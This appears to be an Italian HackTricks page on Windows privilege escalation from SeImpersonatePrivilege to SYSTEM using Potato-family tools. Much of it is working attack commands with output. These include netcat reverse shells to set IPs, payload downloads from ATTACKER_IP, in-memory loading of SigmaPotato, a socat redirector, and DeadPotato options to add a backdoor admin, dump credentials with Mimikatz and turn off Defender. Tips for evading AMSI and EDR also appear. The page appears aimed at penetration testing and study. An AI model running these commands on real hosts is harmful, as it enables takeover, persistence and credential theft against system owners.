# RoguePotato, PrintSpoofer, SharpEfsPotato, GodPotato

{{#include ../../banners/hacktricks-training.md}}

> [!WARNING]
> **JuicyPotato non funziona** su Windows Server 2019 e Windows 10 dalla build 1809 in poi. Tuttavia, [**PrintSpoofer**](https://github.com/itm4n/PrintSpoofer), [**RoguePotato**](https://github.com/antonioCoco/RoguePotato), [**SharpEfsPotato**](https://github.com/bugch3ck/SharpEfsPotato), [**GodPotato**](https://github.com/BeichenDream/GodPotato), [**EfsPotato**](https://github.com/zcgonvh/EfsPotato), [**DCOMPotato**](https://github.com/zcgonvh/DCOMPotato) possono essere usati per **sfruttare gli stessi privilegi e ottenere l'accesso a livello di `NT AUTHORITY\SYSTEM`** . Questo [articolo del blog](https://itm4n.github.io/printspoofer-abusing-impersonate-privileges/) approfondisce lo strumento `PrintSpoofer`, che può essere usato per sfruttare i privilegi di impersonificazione sugli host Windows 10 e Server 2019 dove JuicyPotato non funziona più.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>

> [!TIP]
> Una moderna alternativa, aggiornata frequentemente nel 2024–2025, è SigmaPotato (un fork di GodPotato), che aggiunge l'utilizzo di reflection in memoria/.NET e un supporto esteso per i sistemi operativi. Vedi l'esempio di utilizzo rapido qui sotto e il repository nei Riferimenti.

Pagine correlate per approfondimenti e tecniche manuali:

{{#ref}}
seimpersonate-from-high-to-system.md
{{#endref}}

{{#ref}}
from-high-integrity-to-system-with-name-pipes.md
{{#endref}}

{{#ref}}
privilege-escalation-abusing-tokens.md
{{#endref}}

## <span class="translation-source-anchor" id="requirements-and-common-gotchas"></span>Requisiti e problemi comuni

Tutte le tecniche seguenti si basano sull'abuso di un servizio privilegiato in grado di impersonificare, da un contesto che dispone di uno dei seguenti privilegi:

- SeImpersonatePrivilege (il più comune) o SeAssignPrimaryTokenPrivilege
- Non è richiesto un livello di integrità elevato se il token dispone già di SeImpersonatePrivilege (situazione tipica per molti account di servizio, come IIS AppPool, MSSQL ecc.)

Controllare rapidamente i privilegi:

```cmd
whoami /priv | findstr /i impersonate
```

Note operative:

- Se la shell viene eseguita con un token limitato privo di SeImpersonatePrivilege (caso comune per Local Service/Network Service in alcuni contesti), ripristina i privilegi predefiniti dell'account con FullPowers, quindi esegui un Potato. Esempio: `FullPowers.exe -c "cmd /c whoami /priv" -z`<sup>[[10]](#references)[[11]](#references)</sup>
- Il token di un processo può avere meno privilegi rispetto a un altro token dello stesso account di servizio o della stessa sessione di accesso. In alcune configurazioni, un client di named pipe nella stessa sessione può esporre un token diverso con SeImpersonatePrivilege, ma `RequiredPrivileges`, configurato per il servizio, e `whoami /priv` descrivono aspetti diversi e non dimostrano che tale token sia disponibile. Verifica il token effettivo prima di valutare un percorso di impersonificazione.
- PrintSpoofer richiede che il servizio Print Spooler sia in esecuzione e raggiungibile tramite l'endpoint RPC locale (spoolss). Negli ambienti protetti in cui Spooler è disabilitato dopo PrintNightmare, preferisci RoguePotato/GodPotato/DCOMPotato/EfsPotato.
- RoguePotato richiede un resolver OXID raggiungibile sulla porta TCP/135. Se il traffico in uscita è bloccato, usa un redirector/port-forwarder (vedi l'esempio qui sotto). Controlla i flag supportati dalla build in uso.
- EfsPotato/SharpEfsPotato sfruttano MS-EFSR; se una pipe è bloccata, prova pipe alternative (lsarpc, efsrpc, samr, lsass, netlogon).
- L'errore 0x6d3 durante RpcBindingSetAuthInfo indica in genere un servizio di autenticazione RPC sconosciuto o non supportato; prova una pipe/trasporto diverso oppure verifica che il servizio di destinazione sia in esecuzione.
- I fork “tuttofare” come DeadPotato includono moduli di payload aggiuntivi (Mimikatz/SharpHound/Defender off) che scrivono su disco; aspettati un rilevamento da parte degli EDR più elevato rispetto alle versioni originali più essenziali.

## <span class="translation-source-anchor" id="quick-demo"></span>Demo rapida

### PrintSpoofer

```bash
c:\PrintSpoofer.exe -c "c:\tools\nc.exe 10.10.10.10 443 -e cmd"

--------------------------------------------------------------------------------

[+] Found privilege: SeImpersonatePrivilege

[+] Named pipe listening...

[+] CreateProcessAsUser() OK

NULL

```

Notes:
- Puoi usare -i per avviare un processo interattivo nella console corrente oppure -c per eseguire un comando su una sola riga.
- Richiede il servizio Spooler. Se è disabilitato, l'operazione non riuscirà.

### RoguePotato

```bash
c:\RoguePotato.exe -r 10.10.10.10 -e "cmd.exe /c whoami" -l 9999
```

Nell'[utilizzo upstream](https://github.com/antonioCoco/RoguePotato#usage), `-e` specifica il comando, `-l` seleziona la porta del resolver locale e l'opzionale `-c` seleziona un CLSID. Se l'attivazione COM avvia un servizio il cui percorso dell'eseguibile è già stato modificato, tale servizio può eseguire il comando modificato indipendentemente dall'impersonificazione del token; esamina la configurazione del servizio prima di attribuire a questa tecnica l'esecuzione osservata come SYSTEM.

Se la porta 135 in uscita è bloccata, instrada il resolver OXID tramite socat sul redirector:<sup>[[9]](#references)</sup>

```bash
# On attacker redirector (must listen on TCP/135 and forward to victim:9999)
socat tcp-listen:135,reuseaddr,fork tcp:VICTIM_IP:9999

# On victim, run RoguePotato with local resolver on 9999 and -r pointing to the redirector IP
RoguePotato.exe -r REDIRECTOR_IP -e "cmd.exe /c whoami" -l 9999
```

### PrintNotifyPotato

PrintNotifyPotato è una nuova tecnica di abuso COM, rilasciata alla fine del 2022, che prende di mira il servizio **PrintNotify** invece di Spooler/BITS. Il binario crea un'istanza del server COM PrintNotify, sostituisce `IUnknown` con un oggetto falso, quindi attiva una callback privilegiata tramite `CreatePointerMoniker`. Quando il servizio PrintNotify (in esecuzione come **SYSTEM**) si riconnette, il processo duplica il token restituito e avvia il payload specificato con privilegi completi.<sup>[[13]](#references)</sup>

Note operative principali:

* Funziona su Windows 10/11 e Windows Server 2012–2022, purché sia installato il servizio Print Workflow/PrintNotify (è presente anche quando lo Spooler legacy è disabilitato dopo PrintNightmare).
* Richiede che il contesto chiamante disponga di **SeImpersonatePrivilege** (tipico degli account di servizio IIS APPPOOL, MSSQL e delle attività pianificate).
* Accetta sia un comando diretto sia una modalità interattiva, così puoi restare nella console originale. Esempio:

  ```cmd
  PrintNotifyPotato.exe cmd /c "powershell -ep bypass -File C:\ProgramData\stage.ps1"
  PrintNotifyPotato.exe whoami
  ```

* Essendo basato esclusivamente su COM, non richiede listener di named pipe né redirector esterni: è quindi un sostituto immediato sugli host in cui Defender blocca l'associazione RPC di RoguePotato.

Operatori come Ink Dragon eseguono PrintNotifyPotato subito dopo aver ottenuto l'esecuzione di codice remoto tramite ViewState su SharePoint, per passare dal processo worker `w3wp.exe` a SYSTEM prima di installare ShadowPad.<sup>[[14]](#references)</sup>

### SharpEfsPotato

```bash
> SharpEfsPotato.exe -p C:\Windows\system32\WindowsPowerShell\v1.0\powershell.exe -a "whoami | Set-Content C:\temp\w.log"
SharpEfsPotato by @bugch3ck
  Local privilege escalation from SeImpersonatePrivilege using EfsRpc.

  Built from SweetPotato by @_EthicalChaos_ and SharpSystemTriggers/SharpEfsTrigger by @cube0x0.

[+] Triggering name pipe access on evil PIPE \\localhost/pipe/c56e1f1f-f91c-4435-85df-6e158f68acd2/\c56e1f1f-f91c-4435-85df-6e158f68acd2\c56e1f1f-f91c-4435-85df-6e158f68acd2
df1941c5-fe89-4e79-bf10-463657acf44d@ncalrpc:
[x]RpcBindingSetAuthInfo failed with status 0x6d3
[+] Server connected to our evil RPC pipe
[+] Duplicated impersonation token ready for process creation
[+] Intercepted and authenticated successfully, launching program
[+] Process created, enjoy!

C:\temp>type C:\temp\w.log
nt authority\system
```

### EfsPotato

```bash
> EfsPotato.exe "whoami"
Exploit for EfsPotato(MS-EFSR EfsRpcEncryptFileSrv with SeImpersonatePrivilege local privalege escalation vulnerability).
Part of GMH's fuck Tools, Code By zcgonvh.
CVE-2021-36942 patch bypass (EfsRpcEncryptFileSrv method) + alternative pipes support by Pablo Martinez (@xassiz) [www.blackarrow.net]

[+] Current user: NT Service\MSSQLSERVER
[+] Pipe: \pipe\lsarpc
[!] binding ok (handle=aeee30)
[+] Get Token: 888
[!] process with pid: 3696 created.
==============================
[x] EfsRpcEncryptFileSrv failed: 1818

nt authority\system
```

Suggerimento: se una pipe non funziona o viene bloccata dall'EDR, prova le altre pipe supportate:

```text
EfsPotato <cmd> [pipe]
  pipe -> lsarpc|efsrpc|samr|lsass|netlogon (default=lsarpc)
```

### GodPotato

```bash
> GodPotato -cmd "cmd /c whoami"
# You can achieve a reverse shell like this.
> GodPotato -cmd "nc -t -e C:\Windows\System32\cmd.exe 192.168.1.102 2012"
```

Notes:
- Funziona su Windows 8/8.1–11 e Server 2012–2022 quando è presente SeImpersonatePrivilege.
- Scarica il binario corrispondente al runtime installato (ad es. `GodPotato-NET4.exe` su un moderno Server 2022).
- Se il tuo primitivo di esecuzione iniziale è una webshell/UI con timeout brevi, prepara il payload come script e chiedi a GodPotato di eseguirlo, invece di usare un lungo comando inline.<sup>[[12]](#references)</sup>

Procedura rapida di staging da una directory webroot IIS scrivibile:

```powershell
iwr http://ATTACKER_IP/GodPotato-NET4.exe -OutFile gp.exe
iwr http://ATTACKER_IP/shell.ps1 -OutFile shell.ps1  # contains your revshell
./gp.exe -cmd "powershell -ep bypass C:\inetpub\wwwroot\shell.ps1"
```

### DCOMPotato

![immagine](https://github.com/user-attachments/assets/a3153095-e298-4a4b-ab23-b55513b60caa)

DCOMPotato offre due varianti che prendono di mira oggetti DCOM di servizi che, per impostazione predefinita, usano RPC_C_IMP_LEVEL_IMPERSONATE. Compila o usa i binari forniti ed esegui il comando:

```cmd
# PrinterNotify variant
PrinterNotifyPotato.exe "cmd /c whoami"

# McpManagementService variant (Server 2022 also)
McpManagementPotato.exe "cmd /c whoami"
```

### <span class="translation-source-anchor" id="sigmapotato-updated-godpotato-fork"></span>SigmaPotato (fork aggiornato di GodPotato)

SigmaPotato aggiunge funzionalità moderne come l'esecuzione in memoria tramite reflection .NET e un helper per le reverse shell PowerShell.<sup>[[8]](#references)</sup>

```powershell
# Load and execute from memory (no disk touch)
[System.Reflection.Assembly]::Load((New-Object System.Net.WebClient).DownloadData("http://ATTACKER_IP/SigmaPotato.exe"))
[SigmaPotato]::Main("cmd /c whoami")

# Or ask it to spawn a PS reverse shell
[SigmaPotato]::Main(@("--revshell","ATTACKER_IP","4444"))
```

Altri vantaggi nelle build 2024–2025 (v1.2.x):
- Flag integrato per le reverse shell `--revshell` e rimozione del limite di 1024 caratteri di PowerShell, così puoi eseguire in un'unica volta payload lunghi che aggirano AMSI.
- Sintassi compatibile con Reflection (`[SigmaPotato]::Main()`), oltre a un rudimentale trucco di evasione AV tramite `VirtualAllocExNuma()` per confondere le euristiche più semplici.
- `SigmaPotatoCore.exe` separato, compilato per .NET 2.0, destinato agli ambienti PowerShell Core.

### <span class="translation-source-anchor" id="deadpotato-2024-godpotato-rework-with-modules"></span>DeadPotato (rielaborazione di GodPotato del 2024 con moduli)

DeadPotato mantiene la catena di impersonificazione OXID/DCOM di GodPotato, ma integra helper post-exploitation che consentono agli operatori di ottenere subito i privilegi SYSTEM ed eseguire attività di persistenza/raccolta senza strumenti aggiuntivi.<sup>[[15]](#references)</sup>

Moduli comuni (richiedono tutti SeImpersonatePrivilege):

- `-cmd "<cmd>"` — avviare un comando arbitrario come SYSTEM.
- `-rev <ip:port>` — reverse shell rapida.
- `-newadmin user:pass` — creare un amministratore locale per la persistenza.
- `-mimi sam|lsa|all` — scaricare ed eseguire Mimikatz per estrarre le credenziali (scrive su disco, è rumoroso).
- `-sharphound` — eseguire la raccolta di SharpHound come SYSTEM.
- `-defender off` — disattivare la protezione in tempo reale di Defender (molto rumoroso).

Esempi di comandi su una riga:

```cmd
# Blind reverse shell
DeadPotato.exe -rev 10.10.14.7:4444

# Drop an admin for later login
DeadPotato.exe -newadmin pwned:P@ssw0rd!

# Run SharpHound immediately after priv-esc
DeadPotato.exe -sharphound
```

Poiché include binari aggiuntivi, aspettati più segnalazioni da AV/EDR; quando la furtività è importante, usa le versioni più leggere di GodPotato/SigmaPotato.

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [PrintSpoofer – Sfruttare i privilegi di impersonificazione su Windows 10 e Server 2019](https://itm4n.github.io/printspoofer-abusing-impersonate-privileges/)
- [2] [itm4n/PrintSpoofer](https://github.com/itm4n/PrintSpoofer)
- [3] [antonioCoco/RoguePotato](https://github.com/antonioCoco/RoguePotato)
- [4] [bugch3ck/SharpEfsPotato](https://github.com/bugch3ck/SharpEfsPotato)
- [5] [BeichenDream/GodPotato](https://github.com/BeichenDream/GodPotato)
- [6] [zcgonvh/EfsPotato](https://github.com/zcgonvh/EfsPotato)
- [7] [zcgonvh/DCOMPotato](https://github.com/zcgonvh/DCOMPotato)
- [8] [tylerdotrar/SigmaPotato](https://github.com/tylerdotrar/SigmaPotato)
- [9] [Niente più JuicyPotato? Roba vecchia, benvenuto RoguePotato](https://decoder.cloud/2020/05/11/no-more-juicypotato-old-story-welcome-roguepotato/)
- [10] [FullPowers – Ripristinare i privilegi predefiniti dei token per gli account di servizio](https://github.com/itm4n/FullPowers)
- [11] [HTB: Media — fuga NTLM di WMP → junction NTFS verso la webroot, RCE → FullPowers + GodPotato per ottenere SYSTEM](https://0xdf.gitlab.io/2025/09/04/htb-media.html)
- [12] [HTB: Job — macro di LibreOffice → webshell IIS → GodPotato per ottenere SYSTEM](https://0xdf.gitlab.io/2026/01/26/htb-job.html)
- [13] [BeichenDream/PrintNotifyPotato](https://github.com/BeichenDream/PrintNotifyPotato)
- [14] [Check Point Research – Dentro Ink Dragon: svelare la rete di relay e il funzionamento interno di un'operazione offensiva furtiva](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [15] [DeadPotato – rielaborazione di GodPotato con moduli post-ex integrati](https://github.com/lypd0/DeadPotato)

{{#include ../../banners/hacktricks-training.md}}
